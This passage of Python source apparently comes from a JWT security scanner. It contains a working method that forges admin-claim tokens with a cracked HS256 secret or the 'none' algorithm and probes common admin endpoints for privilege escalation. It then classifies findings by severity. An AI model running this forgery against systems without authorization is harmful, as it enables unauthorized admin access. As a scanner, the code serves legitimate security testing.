        grants elevated privileges.

        Returns a JWTResult with admin_escalated=True, or None.
        """
        # Build admin payload
        admin_payload = payload.copy()
        admin_payload["exp"] = int(time.time()) + 3600
        # Escalate all known claim patterns
        admin_payload["role"] = "admin"
        admin_payload["admin"] = True
        admin_payload["is_admin"] = True
        if "sub" in admin_payload:
            admin_payload["sub"] = "admin"
        if "permissions" in admin_payload:
            admin_payload["permissions"] = ["*"]
        if "scope" in admin_payload:
            admin_payload["scope"] = "admin"
        if "groups" in admin_payload:
            admin_payload["groups"] = ["admin", "superadmin"]

        # Forge the token
        if cracked_secret is not None:
            forged = _forge_jwt_hs256(admin_payload, cracked_secret)
        else:
            forged = _forge_jwt_none(admin_payload)

        # Baseline: check original token on admin paths
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        admin_paths = [
            f"{base}/api/admin", f"{base}/admin", f"{base}/api/v1/admin",
            f"{base}/api/users", f"{base}/api/v1/users",
            f"{base}/api/admin/users", f"{base}/dashboard",
            url,  # also check the original URL
        ]

        for admin_url in admin_paths[:6]:
            try:
                # Send original token
                orig_status, orig_len = await self._send_with_token(
                    admin_url, session, original_token
                )
                # Send admin-forged token
                forge_status, forge_len = await self._send_with_token(
                    admin_url, session, forged
                )

                if not orig_status or not forge_status:
                    continue

                # Escalation confirmed: was blocked before, now allowed
                if orig_status in (401, 403) and forge_status < 400:
                    return JWTResult(
                        url=admin_url,
                        vulnerable=True,
                        technique="JWT admin escalation (forged admin claims)",
                        original_token=original_token[:50] + "...",
                        forged_token=forged[:50] + "...",
                        confidence=0.95,
                        admin_escalated=True,
                        forged_verified=True,
                        severity="critical",
                        details=(f"Admin access gained: {orig_status} → {forge_status} "
                                 f"at {admin_url}"),
                    )

                # Both succeed but forged returns more content (admin data)
                if forge_status < 400 and forge_len > orig_len * 1.3 and forge_len > 200:
                    # Check for admin indicators in forged response
                    try:
                        async with self.semaphore:
                            async with session.get(
                                admin_url, ssl=False, proxy=self.proxy,
                                headers={"Authorization": f"Bearer {forged}",
                                         "User-Agent": self.user_agent},
                                timeout=aiohttp.ClientTimeout(total=self.timeout),
                            ) as resp:
                                body = await resp.text(errors="ignore")
                        admin_hits = len(self._ADMIN_INDICATORS.findall(body))
                        if admin_hits > 0:
                            return JWTResult(
                                url=admin_url,
                                vulnerable=True,
                                technique="JWT admin escalation (admin content detected)",
                                original_token=original_token[:50] + "...",
                                forged_token=forged[:50] + "...",
                                confidence=0.85,
                                admin_escalated=True,
                                forged_verified=True,
                                severity="critical",
                                details=(f"Forged admin token returned admin content "
                                         f"({admin_hits} indicators) at {admin_url}"),
                            )
                    except Exception:
                        pass

            except Exception as e:
                logger.debug(f"JWT admin escalation error: {e}")

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v2.0: SEVERITY CLASSIFICATION
    # ═══════════════════════════════════════════════════════════════

    @staticmethod
    def classify_severity(result: 'JWTResult') -> str:
        """Classify severity for a JWTResult.

        Returns one of: critical, high, medium, low.
        Mutates ``result.severity`` in-place and returns it.
        """
        technique_lower = result.technique.lower()

        # Critical: admin escalation, forged accepted, algorithm confusion
        if result.admin_escalated:
            sev = "critical"
        elif result.forged_verified:
            sev = "critical"
        elif "algorithm confusion" in technique_lower:
            sev = "critical"
        elif "rsa" in technique_lower and "hs256" in technique_lower:
            sev = "critical"
        elif "ecdsa" in technique_lower:
            sev = "critical"
        elif "weak secret" in technique_lower:
            sev = "critical" if result.confidence >= 0.9 else "high"
        # High: none alg, kid injection, jwk injection, claim tampering
        elif "none" in technique_lower and "alg" in technique_lower:
            sev = "high"
        elif "kid" in technique_lower:
            sev = "high"
        elif "jwk" in technique_lower or "jku" in technique_lower:
            sev = "high"
        elif "claim" in technique_lower or "tampering" in technique_lower:
            sev = "high"
        # Medium: expired, replay
        elif "expired" in technique_lower:
            sev = "medium"
        elif "replay" in technique_lower:
            sev = "medium"
        else:
            sev = "high"

        result.severity = sev
        return sev
